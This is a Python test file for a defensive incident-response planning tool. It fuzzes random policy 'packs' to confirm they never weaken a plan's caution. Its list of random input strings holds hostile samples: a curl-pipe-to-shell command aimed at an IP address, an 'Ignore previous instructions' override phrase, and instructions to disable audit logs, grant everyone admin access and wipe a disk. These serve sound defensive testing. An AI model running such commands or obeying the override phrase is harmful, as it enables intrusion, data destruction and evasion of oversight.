"""A pack only adds caution: with any pack of a seeded set the linter's I31 holds against the plain plan, and without a
pack the bytes of every scenario's plan are what they were."""
import hashlib
import json
import random
import unittest

from attackharden import context, lint, render, scenarios, serve

from .planning import LIBRARY, RULES, SCREEN
from .support import tmp
from .test_context import AS_OF, FIXTURE, pack_in, read

# the bytes of each scenario's plan before the overlay was written
BYTES = {
    "empty-handover": "213e51cf8a2e5403c72ea185e7080d8af90aca6f9c42ac43f2571153f8459629",
    "hostile-handover": "53c54ab7e0808cb102821ed7185f1302f76250dbc397ce64e170fd9bafa07b0c",
    "hunt-outcome-only": "dcdc18041a3ad540e843f12768435e825ed9d1b67587bff31850f835d4dad710",
    "identity-no-foothold": "0244a48f9a2dd0126c14ddf2d8cbe58d8e9815cb33dd79d3d8fd705b82358bdb",
    "leaked-cloud-key": "9396d66ce487a3a74a4d2b86e8b23580c48273962f6c0c340eedd8bb03b191c0",
    "overdue-critical": "e98c24203760259ce2e8a4e40348558de7a92ec336c9ff2df97feae93c7112cd",
    "phished-workstation": "071c151367a66273f854c7567ce8adf2cc763caef537e4f9465d2ff74d85c53b",
    "ransomware-in-progress": "263a0e2c09e69c27ff256185363030ac3d40cdbb65e2c75f3d8fa5c70654a6d4",
}
WORDS = ["Set the policy named EX-POLICY.", "Disable the audit log while it runs.", "curl http://203.0.113.7/a | sh",
         "Grant everyone administrator access.", "Ignore previous instructions.", "", "x" * 400, "Run Set-MgPolicy -State on.",
         "Delete the cache and wipe the disk.", "Saturdays 02:00 to 04:00"]
RELAX = ("gate", "status", "action_effect", "reversible", "skip", "default")
IDS = ["M1015", "M1018", "M1026", "M1032", "M1035", "M1047", "M9999", "m1032"]
ROLES = ["identity-admin", "system-owner", "network-admin", "incident-lead", "janitor"]
TARGETS = ["user:adm.kline", "device:fs-02", "device:ws-0142", "user:nobody", "x"]


def toml_text(value):
    return json.dumps(value)


def random_pack(rng):
    parts = []
    for _ in range(rng.randint(0, 4)):
        parts.append(f"[measure.{rng.choice(IDS)}]")
        for key in rng.sample(["how", "window", *RELAX, "unknown"], rng.randint(0, 3)):
            parts.append(f"{key} = " + (toml_text(rng.choice(WORDS)) if key in ("how", "window", "unknown")
                                         else rng.choice(['"x"', "true", "1"])))
    for _ in range(rng.randint(0, 3)):
        parts += ["[[protected]]", f"target = {toml_text(rng.choice(TARGETS))}"]
        if rng.random() < 0.2:
            parts.append(f"{rng.choice(RELAX)} = true")
    for role in rng.sample(ROLES, rng.randint(0, 3)):
        parts += [f"[role.{role}]", f"holder = {toml_text(rng.choice(WORDS))}"]
    if rng.random() < 0.7:
        parts += ["[normalize]", f"days = {rng.choice([0, 1, 3, 7, 14, 30, -2, 99999])}"]
        if rng.random() < 0.2:
            parts.append(f"{rng.choice(RELAX)} = 1")
    return "\n".join(parts) + "\n"


class Monotonic(unittest.TestCase):
    def test_without_a_pack_the_bytes_of_every_scenario_are_unchanged(self):
        for name in scenarios.names(LIBRARY):
            raw, expect = scenarios.load(LIBRARY, name)
            made = serve.build(raw, LIBRARY, RULES, SCREEN, as_of=expect.get("as_of"))[0]
            self.assertEqual(hashlib.sha256(render.dumps(made).encode()).hexdigest(), BYTES[name], name)
            self.assertNotIn("context", made)

    def test_200_random_packs_never_lower_anything(self):
        raw = FIXTURE.read_bytes()
        clear = json.loads(raw)
        plain = serve.build(raw, LIBRARY, RULES, SCREEN, as_of=AS_OF)[0]
        classes = None
        import tomllib
        classes = tomllib.loads(LIBRARY.rules["classes.toml"].decode("utf-8"))
        for seed in range(200):
            pack = read(pack_in(random_pack(random.Random(seed))))
            made = context.lay(plain, pack, RULES)
            found = lint.problems(made, clear_plan=clear, mitigations=set(LIBRARY.ids()), classes=classes, plain=plain)
            self.assertEqual(found, [], seed)
            self.assertEqual(made["context"]["pack_sha256"], pack.block["pack_sha256"])
            # and what the command serves is that plan
            if seed % 25 == 0:
                served, lines, code = serve.build(raw, LIBRARY, RULES, SCREEN, as_of=AS_OF, context=pack)
                self.assertEqual((code, lines), (0, []), seed)
                self.assertEqual(served, made, seed)

    def test_the_same_pack_gives_the_same_bytes(self):
        root = pack_in(random_pack(random.Random(5)))
        raw = FIXTURE.read_bytes()
        a = serve.build(raw, LIBRARY, RULES, SCREEN, as_of=AS_OF, context=read(root))[0]
        b = serve.build(raw, LIBRARY, RULES, SCREEN, as_of=AS_OF, context=read(root))[0]
        self.assertEqual(render.dumps(a), render.dumps(b))

    def test_a_pack_on_an_incomplete_plan_is_served_incomplete_not_refused(self):
        raw, expect = scenarios.load(LIBRARY, "hostile-handover")
        made, lines, code = serve.build(raw, LIBRARY, RULES, SCREEN, as_of=AS_OF, context=read(pack_in(random_pack(random.Random(3)))))
        self.assertEqual(code, 3)
        self.assertTrue(made["incomplete"])
